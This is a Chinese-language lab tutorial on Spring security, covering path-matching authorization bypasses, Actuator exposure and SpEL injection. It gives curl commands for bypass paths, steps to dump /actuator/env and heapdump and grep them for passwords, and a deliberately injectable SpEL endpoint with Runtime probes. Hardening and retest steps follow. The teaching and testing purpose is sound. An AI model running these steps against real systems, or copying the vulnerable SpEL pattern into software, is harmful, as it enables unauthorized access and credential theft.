Spring 安全
========================================

本节导学
----------------------------------------
学完这一节，你能沿着 Filter → DispatcherServlet → Controller 讲清一个请求被谁拦、被谁处理，能在本地复现四种路径匹配绕过，能按步骤取出 Actuator 里的凭证，还能写一个最小 SpEL 注入点自己打自己。
前置知识：Servlet 的 filter 与 servlet 映射、HTTP 路径与百分号编码（见 ``network/http``）、Java 表达式的基本写法。
工作中它出现在：Spring Boot 项目的上线自查、白盒审计里的鉴权链检查、应急时判断某个管理端点有没有被读过。

原理
----------------------------------------
一个请求进入 Spring 应用要经过四层，每层都按自己的规则解释 URL。
1. 容器按 servlet 映射把请求交给 ``DispatcherServlet``
2. 容器与框架各自做一次路径规范化，对 ``..``、``;``、``%2e`` 的处理并不统一
3. 安全过滤器链在进入 MVC 之前做鉴权判断
4. MVC 的 handler 映射再按自己的 pattern 找到 Controller

只要第 3 层和第 4 层对同一个 URL 得出不同结论，就会出现"鉴权认为不在保护范围、路由却把它交给了受保护接口"。
类比：门卫手里一份名单，前台手里另一份索引。你说"我找 admin 部门"，门卫查不到这个名字就放你进大厅，前台按另一套索引把你领进了 admin 办公室。
因果链：路径规范化规则不一致 → 鉴权匹配不到规则 → 过滤器放行 → 路由仍能命中真实处理方法 → 未授权访问成立。

分类与判断
----------------------------------------
按攻击面分五类，每类一句判据。
- 鉴权与路由解析差异：同一接口在两种路径写法下结论不同，判据是"403 与 200 同时存在"
- Actuator 暴露：管理端点可被匿名访问，判据是 ``/actuator`` 或健康检查路径返回 JSON
- 表达式求值：用户输入进入 SpEL，判据是参数里能出现 ``#{`` 而不被拒绝
- 数据绑定：请求参数能写到对象属性图，判据是存在 POJO 参数绑定且属性名可控
- 依赖链：Hessian、XStream、Jackson 默认类型，判据是依赖里出现这些库且存在对应输入入口

前置知识速查
----------------------------------------
- 拦截位置：Filter 在 servlet 之前，Interceptor 在 handler 之前，两者匹配规则不同
- 匹配函数差异：``antMatchers``、``mvcMatchers``、``requestMatchers`` 对结尾斜杠与后缀的严格程度不同
- 分号矩阵参数：``/admin;x=1`` 在部分容器中会被截成 ``/admin``，另一些视为不同路径
- 编码层级：``%2e`` 是一次编码，``%252e`` 是两次，容器与框架解码次数不一致
- Actuator 前缀：默认 ``/actuator``，常见改动为 ``/manage``、独立管理端口、自定义 base-path

环境准备
----------------------------------------
- 最小应用：用 Spring Initializr 生成 web + security + actuator，``mvn spring-boot:run``，端口写 PORT
- 打开日志：``logging.level.org.springframework.security=DEBUG``、``logging.level.org.springframework.web=DEBUG``
- 靶场：vulhub 中对应版本的 Spring 环境；SpEL 与 Actuator 用自建 demo 更快
- 工具：curl 足够，多组路径重放时写个循环脚本

第一步：看四层各自看到的路径
----------------------------------------
::

    # 在自定义 Filter 里打印容器给出的三种路径
    String uri = request.getRequestURI();        // 原始，未解码
    String servletPath = request.getServletPath();
    String pathInfo = request.getPathInfo();

    # 三个路径做对照
    curl -i http://TARGET:PORT/admin
    curl -i http://TARGET:PORT/admin;x=1
    curl -i http://TARGET:PORT/admin/..;/admin

应看到：第一组返回 401 或 403；后两组在部分版本上返回 200。日志里 requestURI 保留了分号，而 handler 映射打印的路径已去掉分号——这就是"两次解释"的现场。

第二步：四种路径写法逐一验证
----------------------------------------
- 分号矩阵参数：``/admin;x=1``，部分容器把分号之后当参数丢掉
- 路径穿越：``/admin/..;/admin``，``..;`` 让规范化停在上层，路由仍能命中
- 编码变形：``/admin/%2e%2e/admin``、``/%61dmin``，观察容器解码次数
- 后缀与结尾斜杠：``/admin.json``、``/admin/``，旧版本开启后缀匹配会映射到 ``/admin``

每组只改一处，其余保持不变，逐条记录状态码与响应体。判据只有一条：鉴权层的结论与业务层的结论不一致。

第三步：Actuator 暴露面的利用步骤
----------------------------------------
::

    # 1) 定位前缀
    curl -s http://TARGET:PORT/actuator
    curl -s http://TARGET:PORT/manage/actuator

    # 2) 读环境与配置，找数据库口令与云密钥
    curl -s http://TARGET:PORT/actuator/env | head -40

    # 3) 下载堆转储，本地搜凭证
    curl -s -o heap.bin http://TARGET:PORT/actuator/heapdump
    strings heap.bin | grep -iE 'password|secret|accesskey' | head

    # 4) 取全部路由，为后续找接口
    curl -s http://TARGET:PORT/actuator/mappings | head -40

应看到：``/actuator`` 返回可用端点清单；``env`` 返回属性键值；``heapdump`` 下来的文件几十兆起，字符串里常能直接搜到明文口令。若返回 401，说明端点有保护，继续找未加保护的子路径或换前缀。

第四步：SpEL 注入的最小复现
----------------------------------------
::

    # 一个故意的错误写法：用户输入直接拼进表达式
    @GetMapping("/calc")
    public String calc(@RequestParam String expr) {
        ExpressionParser p = new SpelExpressionParser();
        return p.parseExpression(expr).getValue().toString();
    }

    # 一级探针：算术，确认输入进了表达式
    curl 'http://TARGET:PORT/calc?expr=7*7'

    # 二级探针：类型访问能力
    curl 'http://TARGET:PORT/calc?expr=T(java.lang.Runtime).getRuntime().freeMemory()'

应看到：第一条返回 49，说明输入被当成表达式求值；第二条返回一个数字，说明 ``T()`` 能访问任意类，这条路已经能走到命令执行。
判读要点：先用算术与类访问两级探针，再谈执行，这样能区分"字符串被拼接"与"表达式被求值"。

第五步：按清单加固并复验
----------------------------------------
- Actuator 只暴露 ``health``，其余显式关闭；管理端口独立并限制来源
- 关闭堆栈回显：``server.error.include-stacktrace=never``，生产关闭 devtools
- 鉴权与路由用同一套匹配器，显式拒绝含分号与多重编码的路径
- 表达式不接受外部字符串；无法避免时改用 ``SimpleEvaluationContext`` 限制能力
- 依赖统一 BOM 管理，定期升级 gateway、security、hessian、jackson

复验方式：把第二步的四组路径重跑，应全部 403 或 404；第三步的端点应全部 404。

验证与判读
----------------------------------------
- 鉴权绕过的证据是"同一业务动作在两种写法下都成功"，只看 200 不够，要看响应体是否真是受保护数据
- Actuator 的证据是端点返回结构化数据，而不是一张报错页
- SpEL 的证据是表达式被求值并算出结果，而不是报错信息里出现了你的输入
- 失败时先查三件事：路径是否被前置网关重写、端点前缀是否改动、过滤器是否在 MVC 之前就拒绝

常见坑
----------------------------------------
- 现象：``/admin;x=1`` 返回 404。原因：容器已关闭分号支持，改用穿越写法。
- 现象：heapdump 下载失败。原因：端点只开在管理端口或需要认证，先确认端口与前缀。
- 现象：SpEL 探针报语法错。原因：输入被转义或包了引号，实际并未求值。
- 现象：本地成功、线上失败。原因：线上前置了 Nginx 或网关，路径已被重写或归一。
- 现象：规则漏配。原因：``antMatchers`` 与 ``mvcMatchers`` 混用，两套语义对斜杠与后缀判断不同。

练习
----------------------------------------
1. 用 Filter 打印 requestURI 与 servletPath，说明两者何时不同
2. 逐个验证第二步四种写法，记下哪组 403、哪组 200
3. 在本地应用打开 actuator/env，找出三个敏感配置项并说明危害
4. 把 SpEL demo 改成接受用户输入的形式，再写出对应的安全写法
5. 组合题：应用同时开了 actuator 与 gateway，设计一条从"读配置"到"改路由"的验证路径

小结
----------------------------------------
原理：容器、鉴权过滤器、MVC 三层各自解释 URL，解释不一致就产生绕过。
判据：同一接口两种写法结论不同；管理端点可匿名访问；参数能进表达式。
动作：先打路径，再看端点，最后打表达式，收尾按清单加固并复验。

参考链接
----------------------------------------
- `Spring Boot <https://spring.io/projects/spring-boot>`_
- `Spring Security <https://spring.io/projects/spring-security>`_
- `Spring Boot 文档 <https://docs.spring.io/spring-boot/>`_
- `OWASP Deserialization Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html>`_